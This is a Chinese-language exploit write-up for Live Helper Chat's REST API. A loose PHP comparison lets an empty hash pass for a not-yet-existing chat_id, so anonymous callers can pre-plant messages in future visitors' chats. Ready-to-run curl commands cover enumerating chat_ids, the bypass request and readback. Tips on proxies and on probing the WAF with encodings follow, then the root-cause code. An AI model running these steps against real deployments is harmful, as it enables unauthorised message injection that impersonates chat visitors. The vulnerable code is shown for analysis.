# LHC restapi/addmsguser：chat_id 不存在时 hash 校验被 null=='' 绕过 → 匿名向未来 chat_id 预置他人会话消息

## 适用面
Live Helper Chat（LHC）3.x + REST API 模块部署在独立域名（`/index.php/restapi/`、`/index.php/widgetrestapi/`）。该模块不需要 API key，chat_id 自增且可匿名探测。适用于任何 LHC 3.2x/3.26 部署且 restapi 未加鉴权前缀的目标。

## 前置条件
- 零凭据：无需 API key、Cookie、会话。
- chat_id 顺序自增、大约每分钟数个，可匿名二分出当前最大值。
- `Content-Type: application/x-www-form-urlencoded`（发 JSON 体会触发 503 fatal 页，是最常见的失败原因）。
- 本机有系统代理时必须 `curl --noproxy '*'`，否则代理页会造出假 200。

## 复现步骤

### 0) 判活 + 枚举 chat_id（匿名二分）
```bash
curl -sS --noproxy '*' -A "$UA" \
  https://<HOST>/index.php/restapi/isonlinechat/9611340
# 存在 → 200 {"isonline":true}
# 不存在 → 400 {"error":true,"result":"Chat could not be found!"}
```
据此二分出当前最大 chat_id，取其后的空闲 id（示例当时 9611240→9611347 持续增长）。

### 1) 对照：chat 已存在 + 错误 hash → 被拒（证明校验确实存在）
```bash
curl -sS --noproxy '*' -A "$UA" -X POST \
  https://<HOST>/index.php/restapi/addmsguser \
  -d 'chat_id=9611340&hash=0000000000000000000000000000000000000000&msg=write_bad'
# → 200 {"error":true,"r":"Bu sohbete mesaj gönderemezsiniz..."}
```

### 2) ★ 绕过：chat_id 指向尚不存在的 id，hash 传空
```bash
curl -sS --noproxy '*' -A "$UA" -X POST \
  https://<HOST>/index.php/restapi/addmsguser \
  -d 'chat_id=9611340&hash=&msg=zzq8486ilr1_9611340'
# → 200 {"error":false,"r":""}    消息已 INSERT 进 lh_msg 并 commit
```

### 3) 端到端回读：创建访客 chat，恰好拿到该 id
```bash
curl -sS --noproxy '*' -A "$UA" -X POST \
  https://<HOST>/index.php/widgetrestapi/submitoffline \
  -H 'Content-Type: application/json' -H 'Referer: https://<HOST>/' \
  -d '{"department":2,"theme":1,"mode":"embed","vid":"","fields":{"Username":"r1","Email":"r1@example.com","Question":"q"}}'
# → 200 {"success":true,"hash":"<40字节 hash>"}；该访客 chat 分配到的 id 恰为 9611340

curl -sS --noproxy '*' -A "$UA" -X POST \
  https://<HOST>/index.php/widgetrestapi/fetchmessages \
  -H 'Content-Type: application/json' \
  -d '{"chat_id":9611340,"hash":"<上一步返回的 hash>"}'
# → 200 {"status":0,"messages":["<div ... id=\"32317663\"><span class=\"user-nick-title\">r1</span>
#         <div class=\"chat-left-message\">zzq8486ilr1_9611340</div>..."]}
```
预置消息出现在新访客的会话中，且以该访客昵称显示，同时进入客服面板消息流。

## 判据
1. 空 `hash=` 对**不存在**的 chat_id 返回 `{"error":false,"r":""}`，而对已存在 chat_id 返回错误文案 → 绕过只发生在 chat 不存在的分支。
2. 新建访客 chat 分配到的 id 等于预置 id，`fetchmessages` 中出现预置文本。

## 根因（LHC 3.26 `modules/lhrestapi/addmsguser.php`）
```php
$chat = fetchAndLock($_POST['chat_id']);
if ($chat->hash == $_POST['hash'] && in_array($chat->status, [...])) { ... }
```
缺少 `is_object($chat)`、`isset($_POST['hash'])`、`validateRequest()`。chat 不存在时 `$chat === false`，`false->hash` 得 null，`null == ''` 在 PHP 松比较下为真，状态检查对 null 亦通过 → 直接 `INSERT lh_msg(chat_id=$_POST['chat_id'])` 并 commit。

## 失败原因 / 边界
- `msg` 含 HTML 标签会被前置 CF WAF 403（raw 与 `%3C` 单编码都拦；`%253C` 双编码虽过 WAF，但 PHP 解码回 `%3C` 字面量）→ 该写入是**纯文本消息注入**，不要写成 XSS/output encoding validation。
- chat_id 已被占用时 hash 校验生效，必须打「未来」id；写入后若该 id 长时间未被占用会一直悬空。
- JSON 请求体 → 503；缺 `chat_id`/`msg` → 参数校验失败。
- 同一路径在别的 LHC 版本可能加了 validateRequest()，先用步骤 0/1 做基线对照再下结论。